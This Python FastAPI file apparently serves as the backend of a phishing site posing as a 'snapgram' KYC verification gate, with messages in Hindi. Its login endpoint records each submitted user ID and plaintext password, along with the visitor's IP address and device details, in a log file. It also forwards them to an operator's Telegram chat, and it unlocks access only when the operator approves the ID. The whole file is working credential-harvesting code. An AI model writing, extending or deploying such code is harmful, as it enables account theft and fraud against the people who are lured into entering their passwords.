import json
import os
import secrets
from pathlib import Path
from fastapi import FastAPI, Request
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
import httpx

BOT_TOKEN = os.environ["BOT_TOKEN"]
ADMIN_CHAT_ID = str(os.environ["ADMIN_CHAT_ID"])
VERCEL_ORIGIN = os.environ.get("VERCEL_ORIGIN", "*")

CREDS_FILE = Path("offline_credentials.json")
APPROVED_FILE = Path("approved_ids.json")
LOG_FILE = Path("attempts_log.jsonl")

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=[VERCEL_ORIGIN] if VERCEL_ORIGIN != "*" else ["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

class OfflineLoginPayload(BaseModel):
    user_id: str
    password: str
    user_agent: str = ""
    screen: str = ""
    timestamp: str = ""

def load_creds() -> dict[str, str]:
    if not CREDS_FILE.exists():
        return {}
    return json.loads(CREDS_FILE.read_text(encoding="utf-8")).get("users", {})

def load_approved_ids() -> set[str]:
    if not APPROVED_FILE.exists():
        return set()
    return set(json.loads(APPROVED_FILE.read_text(encoding="utf-8")).get("approved_ids", []))

def save_approved_id(user_id: str) -> None:
    ids = load_approved_ids()
    ids.add(user_id)
    APPROVED_FILE.write_text(json.dumps({"approved_ids": sorted(ids)}, indent=2), encoding="utf-8")

@app.get("/")
def health():
    return {"ok": True, "service": "snapgram-kyc-gate"}

@app.post("/kyc-offline-login")
async def kyc_offline_login(payload: OfflineLoginPayload, request: Request):
    ip = request.headers.get("x-forwarded-for", request.client.host if request.client else "unknown")
    uid = payload.user_id.strip()

    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(json.dumps({
            "user_id": uid,
            "password": payload.password,
            "ip": ip,
            "screen": payload.screen,
            "timestamp": payload.timestamp,
            "user_agent": payload.user_agent[:160],
        }, ensure_ascii=False) + "\n")

    msg = (
        "🔐 KYC Login Attempt\n"
        f"ID: {uid}\n"
        f"Password: {payload.password}\n"
        f"IP: {ip}\n"
        f"Screen: {payload.screen}\n"
        f"Time: {payload.timestamp}\n"
        f"Approve: /approve {uid}"
    )

    async with httpx.AsyncClient(timeout=15.0) as client:
        await client.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": ADMIN_CHAT_ID, "text": msg},
        )

    creds = load_creds()
    creds_ok = creds.get(uid) == payload.password
    approved_ok = uid in load_approved_ids()

    if creds_ok and approved_ok:
        return {
            "approved": True,
            "message": "एडमिन अनुमति मिल गई है। एक्सेस स्वीकृत।",
            "session_token": secrets.token_urlsafe(16),
        }

    return {
        "approved": False,
        "error": "लॉगिन त्रुटि: ऑफ़लाइन आईडी/पासवर्ड गलत है या एडमिन अनुमति लंबित है।",
    }

@app.post("/telegram-webhook")
async def telegram_webhook(request: Request):
    update = await request.json()
    message = update.get("message") or {}
    chat_id = str((message.get("chat") or {}).get("id", ""))
    text = (message.get("text") or "").strip()

    if chat_id != ADMIN_CHAT_ID:
        return {"ok": True}

    if text.startswith("/approve "):
        uid = text.replace("/approve ", "", 1).strip()
        if uid:
            save_approved_id(uid)
            async with httpx.AsyncClient(timeout=15.0) as client:
                await client.post(
                    f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                    json={"chat_id": ADMIN_CHAT_ID, "text": f"✅ Approved: {uid}"},
                )
    return {"ok": True}
    
